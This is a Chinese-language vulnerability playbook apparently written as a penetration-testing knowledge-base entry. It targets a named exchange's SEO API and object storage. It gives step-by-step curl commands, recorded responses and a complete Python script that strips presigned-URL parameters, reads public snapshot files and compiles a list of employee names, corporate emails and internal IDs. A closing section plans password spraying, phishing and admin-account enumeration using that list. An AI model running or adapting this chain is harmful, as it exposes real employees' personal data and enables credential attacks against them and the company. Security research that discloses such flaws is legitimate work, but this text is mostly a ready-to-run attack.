# Bitunix SEO 快照对象公开可读 → 全量员工身份清单

## 一句话
`api.bitunix.com` 的 SEO 微服务公开路由 `/seo/url-info` 匿名下发 SEO runtime 快照的对象键
和一条 SigV4 预签名 URL；但这些 `product/technology/*.json` 对象在 `img.bitunix.com`（OSS 源站）
本身就是 **public-read** —— 把 URL 上全部 `X-Amz-*` 参数删掉照样 200，且与签名 URL 取回内容
逐字节相同。快照内 `items[*].owner` 批量携带内部员工姓名 / 企业邮箱 / 内部 sub，
web / activity / portal 三包即可导出全量员工身份清单。

## 前置条件
- `https://api.bitunix.com`、`https://img.bitunix.com` 443 可达。
- 零 Cookie / 零 Authorization / 零账号 / 零 AWS 凭据。
- 本机若有 TUN / fake-IP / 全局代理：requests 设 `trust_env=False` 并显式指定代理，
  curl 加 `--proxy` 或先 `--noproxy '*'` 做对照；证书异常加 `-k` / `verify=False`。
  否则会拿到代理拦截页，把结果整个判错。
- 串行、间隔 ≥5s，避免 429。

## 第 1 步 · 匿名取对象键与预签名 URL
```http
GET /bitunix-seo-service/api/public/v1/seo/url-info?application=web HTTP/1.1
Host: api.bitunix.com
Accept: application/json
Connection: close
```
```bash
curl -sk --noproxy '*' \
  'https://api.bitunix.com/bitunix-seo-service/api/public/v1/seo/url-info?application=web'
```
实测响应（HTTP 200 / 496B）：
```json
{
  "code": "0",
  "msg": "result.success",
  "data": {
    "version": "snap-20261105092708",
    "seoUrl": "https://img.bitunix.com/product/technology/web_seo_runtime_20261105092708.json?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=<AccessKeyId>/20261105/<region>/s3/aws4_request&X-Amz-Date=...&X-Amz-Expires=...&X-Amz-SignedHeaders=host&X-Amz-Signature=<REDACTED>"
  }
}
```
`application` 取 `web` / `activity` / `portal`。对象名模板：
`product/technology/<application>_seo_runtime_<yyyyMMddHHmmss>.json`。

## 第 2 步 · 删掉全部签名参数，直接读裸对象（关键判据）
```bash
# 把 seoUrl 的问号及之后整段去掉
curl -sk --noproxy '*' -D - -o web.json \
  'https://img.bitunix.com/product/technology/web_seo_runtime_20261105092708.json'
```
实测响应头（HTTP 200）：
```
Content-Length: 1548640
Content-Type: application/json
Cache-Control: public, max-age=2678400
x-oss-request-id: 6AEFD9FA23B11832385D06E2
x-oss-object-type: Normal
```
`x-oss-request-id` / `x-oss-object-type` 证明是 OSS 源站直接应答；
`Cache-Control: public` 说明对象 ACL 本身就是公开读。预签名 URL 只是幌子。

三份快照实测（均无签名 200）：

| application | 对象 | 大小 | sha256[:16] |
|---|---|---|---|
| web | web_seo_runtime_20261105092708.json | 1,548,640 B | （见产物） |
| activity | activity_seo_runtime_20260911100532.json | 938,208 B | 4ca0df3550ccd546 |
| portal | portal_seo_runtime_20260916091007.json | 350,522 B | 51bbc50bea58978e |

activity 与 portal 的裸 GET 内容与各自带签名 URL 取回内容 sha256[:16] 完全一致 →
签名参数无任何实际门槛，且不是单对象个例。

## 第 3 步 · 解析 owner（全量员工清单）
快照结构：
```json
{
  "application": "web",
  "version": "snap-20261105092708",
  "items": [
    {
      "urlPath": "/tradfi",
      "owner": "{\"name\":\"<员工姓名>\",\"email\":\"<员工>@bitunix.io\",\"sub\":\"<8位内部标识>\"}"
    }
  ]
}
```
`owner` 是 **JSON 字符串**（不是对象），需 `json.loads(item["owner"])` 二次解析。
三包合并、按 email / sub 去重，即得内部人员姓名 + 企业邮箱 + 内部 sub 的完整清单。

## 一条命令跑完整链（python3）
```python
import json, hashlib, requests, time

s = requests.Session()
s.trust_env = False          # 不吃系统代理
PROXIES = None               # 或 {"https": "http://<PROXY_HOST>:<PORT>"}

API = "https://api.bitunix.com/bitunix-seo-service/api/public/v1/seo/url-info"
BASE = "https://img.bitunix.com/"

def sha16(b): return hashlib.sha256(b).hexdigest()[:16]

staff = {}
for app in ("web", "activity", "portal"):
    r = s.get(API, params={"application": app}, proxies=PROXIES,
              verify=False, timeout=30)
    r.raise_for_status()
    d = r.json().get("data") or {}
    seo = d.get("seoUrl")
    if not seo:
        print(app, "empty data"); continue

    # 带签名取一份
    signed = s.get(seo, proxies=PROXIES, verify=False, timeout=60).content
    # 删掉所有签名参数取一份
    key = seo.split("?")[0].replace(BASE, "")
    bare = s.get(BASE + key, proxies=PROXIES, verify=False, timeout=60)

    print(app, bare.status_code, len(bare.content),
          "unsigned_ok=", bare.status_code == 200,
          "sha_match=", sha16(signed) == sha16(bare.content),
          "x-oss=", bare.headers.get("x-oss-request-id"))

    if bare.status_code != 200:
        continue
    obj = bare.json()
    for it in obj.get("items", []):
        raw = it.get("owner")
        if not raw:
            continue
        try:
            o = json.loads(raw)          # owner 是 JSON 字符串
        except Exception:
            continue
        if o.get("email"):
            staff[o["email"]] = (o.get("name"), o.get("sub"), it.get("urlPath"))

    time.sleep(5)                         # 串行、限速

print("unique staff:", len(staff))
for e, (n, sub, p) in list(staff.items())[:5]:
    print(e, n, sub, p)
```

## 判据（三条同时成立才算成立）
1. url-info 匿名 200，`code=="0"` 且 `data.seoUrl` 含 `X-Amz-Algorithm=AWS4-HMAC-SHA256`
   （AK 为长期 AccessKeyId，**只记录形态，不入库原值**）。
2. 删掉 query 全部参数后裸 GET 仍 200，响应头有 `x-oss-request-id` / `x-oss-object-type: Normal`
   且 `Cache-Control` 为 public。
3. 裸 GET 与带签名 GET 的 sha256[:16] 与 Content-Length 完全一致（逐字节相同）。

## 负控（必做）
```bash
# 随机键：404 NoSuchKey = 该前缀匿名 GetObject 已放行（只是键不存在）
#          403 AccessDenied = 桶/对象实为私有，本路线不成立
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://img.bitunix.com/product/technology/zz-no-such-<8位随机>.json'
```
若随机键 403，则预签名 URL 是真实门槛，只能报 url-info 泄露对象键与 AccessKeyId，
不要继续声称"对象公开可读"。

## 失败时的常见原因
- `application` 不是 web/activity/portal → 200 但 `data` 为空。
- 只删了 `X-Amz-Signature`，其余 `X-Amz-*` 还在 → 某些实现仍按参数集合校验，回 403；
  要整段 query 全删。
- 预签名 URL 已过期（`X-Amz-Date` + `X-Amz-Expires` 窗口）→ 带签名反而 403；
  裸对象仍可能 200，不要据此判死。
- 响应头只有 CDN 而缺 `x-oss-request-id` → 命中的是 CDN 缓存，换源站域 / 加 Host 直打 OSS 复核。
- 不要爆破对象名：时间戳靠猜代价高，`url-info` 下发的 `version` / `seoUrl` 是权威键。
- 本机 TUN/全局代理未绕过 → 拿到代理页；先 `--noproxy '*'` 对照。

## 影响与后续利用
- 三包合并 = 全量内部员工实名 + 企业邮箱 + 内部 sub（工号/账号维度）。
  可直接用于口令喷洒、钓鱼、管理后台账号枚举。
- 与本目标后台面联动：`bdadmin.bitunix.fun` 的 `/bd-admin/api/public/v1/login`
  （图验门禁可绕，见 KB 1008）与 partners 管理面，用 email / sub 作账号种子。
- 同类产品自查：SEO / CMS 微服务常把 runtime 快照整包丢进对象存储公开桶，
  再用"预签名 URL"接口下发。签名只保护 URL，不保护对象 ACL —— 先删参数再判。

## 与 KB 1022 的关系
KB 1022 是 `/seo/runtime/seo-config` 按 path 单点返回 `data.owner`，面小、定级 low；
本条是 `url-info` → 对象存储对象级 public-read → 整包全量，暴露面与量级不同，独立成条。
两条共用同一份 SEO 数据源，owner 字段同构。